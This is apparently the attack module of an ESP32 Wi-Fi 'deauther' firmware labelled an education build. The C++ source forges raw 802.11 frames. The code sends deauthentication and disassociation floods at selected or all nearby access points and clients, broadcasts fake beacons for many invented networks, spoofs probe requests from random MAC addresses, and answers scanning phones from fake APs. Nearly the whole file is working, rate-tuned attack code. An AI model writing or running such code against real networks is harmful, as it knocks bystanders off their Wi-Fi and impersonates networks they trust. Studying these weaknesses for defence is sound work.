/* ESP32 Deauther (Education Build) - frame forging */

#include "Attack.h"

#include "config.h"
#include "raw80211.h"
#include "Targets.h"
#include "utils.h"

#include <esp_wifi.h>

Attack attack;

namespace {
    /* ---- deauthentication / disassociation ----
       26 bytes: a management header plus a two-byte reason code. That is
       the entire attack. There is no key, no nonce, no sequence check. */
    uint8_t deauth_template[26] = {
        /*  0 -  1 */ 0xC0, 0x00,                         // subtype 12 = deauth (0xA0 = disassoc)
        /*  2 -  3 */ 0x00, 0x00,                         // duration
        /*  4 -  9 */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // addr1: receiver
        /* 10 - 15 */ 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // addr2: transmitter (spoofed AP)
        /* 16 - 21 */ 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, // addr3: BSSID
        /* 22 - 23 */ 0x00, 0x00,                         // sequence control
        /* 24 - 25 */ 0x01, 0x00                          // reason code
    };

    /* ---- beacon ---- */
    uint8_t beacon_template[109] = {
        /*  0 -  3 */ 0x80, 0x00, 0x00, 0x00,             // subtype 8 = beacon
        /*  4 -  9 */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // destination: broadcast
        /* 10 - 15 */ 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // source
        /* 16 - 21 */ 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // BSSID

        /* 22 - 23 */ 0x00, 0x00,                         // sequence control
        /* 24 - 31 */ 0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00, // timestamp
        /* 32 - 33 */ 0x64, 0x00,                         // beacon interval (0x64 = 100ms)
        /* 34 - 35 */ 0x31, 0x00,                         // capability info (0x31 privacy, 0x21 open)

        /* 36 - 37 */ 0x00, 0x20,                         // tag: SSID, length 32
        /* 38 - 69 */ 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,

        /* 70 - 71 */ 0x01, 0x08,                         // tag: supported rates, length 8
        /* 72 - 79 */ 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,

        /* 80 - 82 */ 0x03, 0x01, 0x01,                   // tag: DS parameter set (channel)

        /* 83 -108 */ 0x30, 0x18,                         // tag: RSN, length 24
                      0x01, 0x00,                         // version 1
                      0x00, 0x0f, 0xac, 0x02,             // group cipher: TKIP
                      0x02, 0x00,                         // 2 pairwise ciphers
                      0x00, 0x0f, 0xac, 0x04,             // CCMP
                      0x00, 0x0f, 0xac, 0x04,             // CCMP
                      0x01, 0x00,                         // 1 AKM
                      0x00, 0x0f, 0xac, 0x02,             // PSK
                      0x00, 0x00                          // RSN capabilities
    };

    /* ---- probe request ---- */
    uint8_t probe_template[68] = {
        /*  0 -  1 */ 0x40, 0x00,                         // subtype 4 = probe request
        /*  2 -  3 */ 0x00, 0x00,                         // duration
        /*  4 -  9 */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // destination: broadcast
        /* 10 - 15 */ 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA, // source: spoofed client
        /* 16 - 21 */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // BSSID: broadcast
        /* 22 - 23 */ 0x00, 0x00,                         // sequence control
        /* 24 - 25 */ 0x00, 0x20,                         // tag: SSID, length 32
        /* 26 - 57 */ 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
                      0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20,
        /* 58 - 59 */ 0x01, 0x08,                         // tag: supported rates, length 8
        /* 60 - 67 */ 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c
    };

    /*
       Never attack ourselves.

       If a station scan runs while a phone is connected to the control AP,
       that phone lands in the station list. "deauth all" would then kick
       the very device you are driving the tool from, and the admin AP
       looks like it died. Skip anything whose BSSID is our own softAP.
     */
    /* Most frames one loop pass may emit while catching up on a backlog.
       Keeps a burst from starving HTTP, the OLED and the console. */
    constexpr uint32_t MAX_BURST = 16;

    bool isOurOwnAP(const uint8_t* bssid) {
        uint8_t own[6];

        if (esp_wifi_get_mac(WIFI_IF_AP, own) != ESP_OK) return false;
        return memcmp(own, bssid, 6) == 0;
    }

    void auditLog(const char* what, const char* state) {
#if ATTACK_AUDIT_LOG
        uint32_t s = millis() / 1000;
        Serial.printf("[audit %02u:%02u:%02u] %s %s\r\n", s / 3600, (s / 60) % 60, s % 60, what, state);
#endif
    }
}

namespace {
    /* Probe requests seen by the sniffer, waiting for a reply. Small: if we
       fall behind, dropping a request is harmless because the phone will
       send another within a second. */
    struct ProbeReq {
        uint8_t src[6];
        char    ssid[33];   // empty = wildcard probe, "what is out there?"
        uint8_t channel;
    };

    QueueHandle_t probe_req_queue = nullptr;
}

void Attack::begin() {
    macRandom(spoof_mac);
    rate_time = millis();

    if (!probe_req_queue) probe_req_queue = xQueueCreate(16, sizeof(ProbeReq));
}

void Attack::onProbeRequest(const uint8_t* srcMac, const char* ssid, uint8_t channel) {
    // Only worth answering while we are pretending networks exist.
    if (!beacon.active || !probe_req_queue) return;

    ProbeReq r;

    memcpy(r.src, srcMac, 6);
    strncpy(r.ssid, ssid ? ssid : "", 32);
    r.ssid[32] = 0;
    r.channel  = channel;

    xQueueSend(probe_req_queue, &r, 0);   // never block the WiFi task
}

void Attack::probeResponseUpdate() {
    if (!probe_req_queue) return;

    ProbeReq r;

    while (xQueueReceive(probe_req_queue, &r, 0) == pdTRUE) {
        const int n = targets.ssidCount();

        for (int i = 0; i < n; i++) {
            FakeSSID* s = targets.ssid(i);

            if (!s) continue;

            /* A directed probe names one network - answer only if it is one
               of ours. A wildcard probe (empty SSID) asks "who is there",
               so every fake network answers, which is exactly how a real
               crowd of APs behaves. */
            if (r.ssid[0] != 0 && strcmp(r.ssid, s->ssid) != 0) continue;

            if (sendBeaconLike(0x50, r.src, s->bssid, s->ssid, r.channel, s->wpa2)) {
                presp.counter++;
            }
        }
    }
}

// ===================== FRAME HELPERS ===================== //

void Attack::setSequence(uint8_t* frame) {
    // Sequence control: bits 15..4 = sequence number, bits 3..0 = fragment.
    sequence = (sequence + 1) & 0x0FFF;
    frame[22] = (sequence << 4) & 0xF0;
    frame[23] = (sequence >> 4) & 0xFF;
}

bool Attack::sendFrame(uint8_t* frame, uint16_t len, uint8_t channel) {
    setSequence(frame);

    if (raw80211::send(frame, len, channel)) {
        total_count++;
        return true;
    }
    return false;
}

bool Attack::sendDeauthFrame(const uint8_t* apMac, const uint8_t* staMac, uint8_t reason, uint8_t channel) {
    if (!staMac || !apMac) return false;

    uint8_t frame[sizeof(deauth_template)];
    uint8_t sent = 0;

    memcpy(frame, deauth_template, sizeof(frame));
    memcpy(&frame[4],  staMac, 6);
    memcpy(&frame[10], apMac,  6);
    memcpy(&frame[16], apMac,  6);
    frame[24] = reason;

    // AP -> station: deauth, then disassoc.
    frame[0] = 0xC0;
    if (sendFrame(frame, sizeof(frame), channel)) sent++;

    frame[0] = 0xA0;
    if (sendFrame(frame, sizeof(frame), 0)) sent++;

    // Station -> AP, but only when we have a real station to impersonate.
    // Broadcast makes no sense as a source address.
    if (!macIsBroadcast(staMac)) {
        memcpy(&frame[4],  apMac,  6);
        memcpy(&frame[10], staMac, 6);
        memcpy(&frame[16], staMac, 6);

        frame[0] = 0xC0;
        if (sendFrame(frame, sizeof(frame), 0)) sent++;

        frame[0] = 0xA0;
        if (sendFrame(frame, sizeof(frame), 0)) sent++;
    }

    /* Count frames, not rounds. This used to increment once per call while
       each call puts 2 frames (broadcast target) or 4 frames (named
       station) on the air, so the reported rate was a half to a quarter of
       the truth. */
    deauth.counter += sent;
    return sent > 0;
}

bool Attack::sendBeaconLike(uint8_t subtype, const uint8_t* dst, const uint8_t* bssid,
                            const char* ssid, uint8_t channel, bool wpa2) {
    int ssidLen = strlen(ssid);

    if (ssidLen > 32) ssidLen = 32;

    // Capability info: privacy bit on for WPA2, off for an open network.
    beacon_template[34] = wpa2 ? 0x31 : 0x21;

    memcpy(&beacon_template[4],  dst,   6);
    memcpy(&beacon_template[10], bssid, 6);
    memcpy(&beacon_template[16], bssid, 6);
    memcpy(&beacon_template[38], ssid, ssidLen);
    beacon_template[82] = channel;

    /*
       TSF timestamp, bytes 24-31. The original template had a fixed value,
       so every beacon from a given BSSID claimed the same instant. Laptops
       shrug at that; phones are stricter and can discard an AP whose clock
       never advances, which is one reason the fake networks showed up on a
       laptop but not a handset. Feed it the real microsecond counter.
     */
    uint64_t tsf = (uint64_t)micros();

    for (int i = 0; i < 8; i++) beacon_template[24 + i] = (uint8_t)(tsf >> (8 * i));

    /*
       The template reserves a full 32-byte SSID. A shorter name means the
       tags after it have to slide down, so the frame is rebuilt into a
       correctly sized buffer: header + SSID, then the trailing tags.
       Trailing part is 39 bytes with RSN, 13 without it.
     */
    const uint16_t tailLen  = wpa2 ? 39 : 13;
    const uint16_t frameLen = 38 + ssidLen + tailLen;

    uint8_t frame[109];

    memcpy(frame, beacon_template, 38 + ssidLen);
    frame[0]  = subtype;                                       // 0x80 beacon, 0x50 probe response
    frame[37] = ssidLen;                                       // real SSID tag length
    memcpy(&frame[38 + ssidLen], &beacon_template[70], tailLen);

    return sendFrame(frame, frameLen, channel);
}

bool Attack::sendBeaconFrame(const uint8_t* mac, const char* ssid, uint8_t channel, bool wpa2) {
    if (sendBeaconLike(0x80, BROADCAST_MAC, mac, ssid, channel, wpa2)) {
        beacon.counter++;
        return true;
    }
    return false;
}

bool Attack::sendProbeFrame(const uint8_t* mac, const char* ssid, uint8_t channel) {
    int ssidLen = strlen(ssid);

    if (ssidLen > 32) ssidLen = 32;

    uint8_t frame[sizeof(probe_template)];

    memcpy(frame, probe_template, sizeof(frame));
    memcpy(&frame[10], mac, 6);
    memset(&frame[26], 0x20, 32);
    memcpy(&frame[26], ssid, ssidLen);

    if (sendFrame(frame, sizeof(frame), channel)) {
        probe.counter++;
        return true;
    }
    return false;
}

// ===================== CONTROL ===================== //

void Attack::startDeauth(bool deauthAll) {
    if (!raw80211::injectionAvailable()) {
        Serial.println(F("[!] raw injection unavailable - the driver is rejecting deauth frames."));
        Serial.println(F("    See README 'Injection self-test failed'."));
        return;
    }

    deauth_all = deauthAll;

    int targetCount = deauthAll
                      ? targets.apCount() + targets.stationCount()
                      : targets.apSelectedCount() + targets.stationSelectedCount();

    if (targetCount == 0) {
        Serial.println(F("[deauth] nothing selected - use 'select ap <n>' or 'select sta <n>'"));
        return;
    }

    /*
       deauthUpdate() walks the whole AP+station list one entry per tick and
       skips the entries that are not selected, so the tick rate has to be
       based on the list length, not on how many entries are selected.
       Otherwise selecting 1 AP out of 30 would fire at 1/30th of the rate.
     */
    recalcDeauthInterval();
    deauth.active   = true;
    deauth.target   = 0;
    deauth.last     = micros();

    Serial.printf("[deauth] started against %d target(s)%s\r\n",
                  targetCount, deauthAll ? " (ALL)" : "");

    /*
       Hitting a target on another channel drags the radio there, and the
       admin AP goes with it - so anyone on the web dashboard is dropped.
       That is the radio doing what it must, not a fault, but it surprises
       everyone the first time, so say it out loud.
     */
    for (int i = 0; i < targets.apCount(); i++) {
        AccessPoint* a = targets.ap(i);

        if ((deauthAll || a->selected) && a->channel != ADMIN_AP_CHANNEL) {
            Serial.printf("[deauth] note: target is on channel %u, the admin AP is on %u.\r\n",
                          a->channel, ADMIN_AP_CHANNEL);
            Serial.println(F("[deauth]       The radio follows the target, so the web dashboard"));
            Serial.println(F("[deauth]       will drop. Drive from serial or the OLED, or set"));
            Serial.println(F("[deauth]       ADMIN_AP_CHANNEL to match. It returns on 'deauth stop'."));
            break;
        }
    }

    auditLog("deauth", "START");
}

void Attack::startBeacon() {
    if (targets.ssidCount() == 0) {
        Serial.println(F("[beacon] SSID list is empty - use 'ssid add <name>' or 'ssid random 10'"));
        return;
    }

    // Each SSID must beacon once per BEACON_INTERVAL_MS to look real.
    uint32_t framesPerSecond = targets.ssidCount() * (1000 / BEACON_INTERVAL_MS);

    beacon.interval = 1000000UL / framesPerSecond;
    beacon.active   = true;
    beacon.target   = 0;
    beacon.last     = micros();

    Serial.printf("[beacon] started, advertising %d fake networks\r\n", targets.ssidCount());
    auditLog("beacon", "START");
}

void Attack::startProbe() {
    if (targets.ssidCount() == 0) {
        Serial.println(F("[probe] SSID list is empty - use 'ssid add <name>' or 'ssid random 10'"));
        return;
    }

    probe.interval = 1000000UL / (uint32_t)(targets.ssidCount() * PROBES_PER_SSID);
    probe.active   = true;
    probe.target   = 0;
    probe.last     = micros();

    Serial.printf("[probe] started, faking clients looking for %d networks\r\n", targets.ssidCount());
    auditLog("probe", "START");
}

void Attack::recalcDeauthInterval() {
    /*
       deauthOneTarget() walks the whole AP+station list one entry per tick
       and skips entries that are not selected, so the tick rate is based
       on the list length, not on how many entries are selected. Otherwise
       selecting 1 AP out of 30 would fire at 1/30th of the asked-for rate.
     */
    uint32_t listLen = (uint32_t)(targets.apCount() + targets.stationCount());

    if (listLen == 0) listLen = 1;

    uint32_t ticksPerSecond = (uint32_t)deauths_per_target * listLen;

    if (ticksPerSecond == 0) ticksPerSecond = 1;

    deauth.interval = 1000000UL / ticksPerSecond;
    if (deauth.interval == 0) deauth.interval = 1;
}

void Attack::setDeauthRate(uint16_t perTargetPerSecond) {
    if (perTargetPerSecond < 1)    perTargetPerSecond = 1;
    if (perTargetPerSecond > 1000) perTargetPerSecond = 1000;

    deauths_per_target = perTargetPerSecond;
    recalcDeauthInterval();
}

void Attack::stopDeauth() {
    if (!deauth.active) return;
    deauth.active = false;
    deauth.rate   = 0;
    Serial.println(F("[deauth] stopped"));
    auditLog("deauth", "STOP");
}

void Attack::stopBeacon() {
    if (!beacon.active) return;
    beacon.active = false;
    beacon.rate   = 0;
    Serial.println(F("[beacon] stopped"));
    auditLog("beacon", "STOP");
}

void Attack::stopProbe() {
    if (!probe.active) return;
    probe.active = false;
    probe.rate   = 0;
    Serial.println(F("[probe] stopped"));
    auditLog("probe", "STOP");
}

void Attack::stopAll() {
    stopDeauth();
    stopBeacon();
    stopProbe();
}

// ===================== RUN LOOP ===================== //

void Attack::update() {
    if (anyRunning()) {
        deauthUpdate();
        beaconUpdate();
        probeUpdate();
        probeResponseUpdate();   // answer phones that are actively scanning
    }
    updateRates();
}

void Attack::deauthUpdate() {
    if (!deauth.active) return;

    const uint32_t now     = micros();
    const uint32_t elapsed = now - deauth.last;

    if (elapsed < deauth.interval) return;

    const int apN  = targets.apCount();
    const int staN = targets.stationCount();

    if (apN + staN == 0) {
        stopDeauth();
        return;
    }

    /*
       Fire once for every interval that has elapsed, not once per call.

       loop() sleeps 1 ms to keep the watchdog fed, so a one-shot-per-call
       design silently caps the rate at ~1000 rounds/s regardless of what
       the configured rate asks for. Catching up here decouples the frame
       rate from the loop rate. Bounded so a single pass cannot monopolise
       the CPU, and when we hit that bound we resync rather than build up a
       backlog we can never clear.
     */
    uint32_t due = elapsed / deauth.interval;

    if (due > MAX_BURST) {
        due         = MAX_BURST;
        deauth.last = now;
    } else {
        deauth.last += due * deauth.interval;
    }

    while (due--) {
        if (deauth.target >= apN + staN) deauth.target = 0;
        deauthOneTarget(apN);
        deauth.target++;
    }
}

void Attack::deauthOneTarget(int apN) {
    if (deauth.target < apN) {
        AccessPoint* a = targets.ap(deauth.target);

        // Broadcast deauth: one frame kicks every client off the AP.
        if (a && (deauth_all || a->selected) && !isOurOwnAP(a->bssid)) {
            sendDeauthFrame(a->bssid, BROADCAST_MAC, DEAUTH_REASON, a->channel);
        }
    } else {
        Station* s = targets.station(deauth.target - apN);

        if (s && (deauth_all || s->selected)) {
            AccessPoint* a = targets.ap(s->ap);

            if (a && !isOurOwnAP(a->bssid)) {
                sendDeauthFrame(a->bssid, s->mac, DEAUTH_REASON, a->channel);
            }
        }
    }
}

void Attack::beaconUpdate() {
    if (!beacon.active) return;

    const uint32_t now     = micros();
    const uint32_t elapsed = now - beacon.last;

    if (elapsed < beacon.interval) return;

    if (targets.ssidCount() == 0) {
        stopBeacon();
        return;
    }

    // Same catch-up as deauth: with a long SSID list the required rate is
    // well above one frame per loop pass.
    uint32_t due = elapsed / beacon.interval;

    if (due > MAX_BURST) {
        due         = MAX_BURST;
        beacon.last = now;
    } else {
        beacon.last += due * beacon.interval;
    }

    while (due--) {
        if (beacon.target >= targets.ssidCount()) beacon.target = 0;

        FakeSSID* s = targets.ssid(beacon.target);

        // Each fake network keeps the BSSID it was born with, so scanners
        // see a stable AP rather than a new one every second.
        if (s) sendBeaconFrame(s->bssid, s->ssid, raw80211::getChannel(), s->wpa2);

        beacon.target++;
    }
}

void Attack::probeUpdate() {
    if (!probe.active) return;
    if ((uint32_t)(micros() - probe.last) < probe.interval) return;

    probe.last = micros();

    if (targets.ssidCount() == 0) {
        stopProbe();
        return;
    }

    if (probe.target >= targets.ssidCount()) probe.target = 0;

    FakeSSID* s = targets.ssid(probe.target);

    if (s) {
        uint8_t mac[6];
        memcpy(mac, spoof_mac, 6);
        mac[5] = (uint8_t)probe.target;

        sendProbeFrame(mac, s->ssid, raw80211::getChannel());
    }

    probe.target++;
}

void Attack::updateRates() {
    const uint32_t now = millis();

    if (now - rate_time < 1000) return;

    rate_time     = now;
    deauth.rate   = deauth.counter;
    beacon.rate   = beacon.counter;
    probe.rate    = probe.counter;
    presp.rate    = presp.counter;
    total_rate    = total_count;
    deauth.counter = 0;
    beacon.counter = 0;
    probe.counter  = 0;
    presp.counter  = 0;
    total_count    = 0;

    // Probe requests come from a fresh identity every second - that is what
    // a crowd of separate clients looks like. Beacons deliberately do NOT
    // use this; their BSSIDs are fixed per network (see FakeSSID).
    if (probe.active) macRandom(spoof_mac);
}

// ===================== STATUS ===================== //

String Attack::statusLine() const {
    char buf[128];

    snprintf(buf, sizeof(buf),
             "deauth %s %lu/s | beacon %s %lu/s | probe %s %lu/s | total %lu pkt/s",
             deauth.active ? "ON " : "off", (unsigned long)deauth.rate,
             beacon.active ? "ON " : "off", (unsigned long)beacon.rate,
             probe.active  ? "ON " : "off", (unsigned long)probe.rate,
             (unsigned long)total_rate);
    return String(buf);
}

String Attack::statusJSON() const {
    String json = "{";

    json += "\"deauth\":{\"active\":" + String(deauth.active ? "true" : "false") + ",\"pps\":" + String(deauth.rate) + "},";
    json += "\"beacon\":{\"active\":" + String(beacon.active ? "true" : "false") + ",\"pps\":" + String(beacon.rate) + "},";
    json += "\"probe\":{\"active\":"  + String(probe.active  ? "true" : "false") + ",\"pps\":" + String(probe.rate)  + "},";
    json += "\"total\":" + String(total_rate);
    json += "}";
    return json;
}
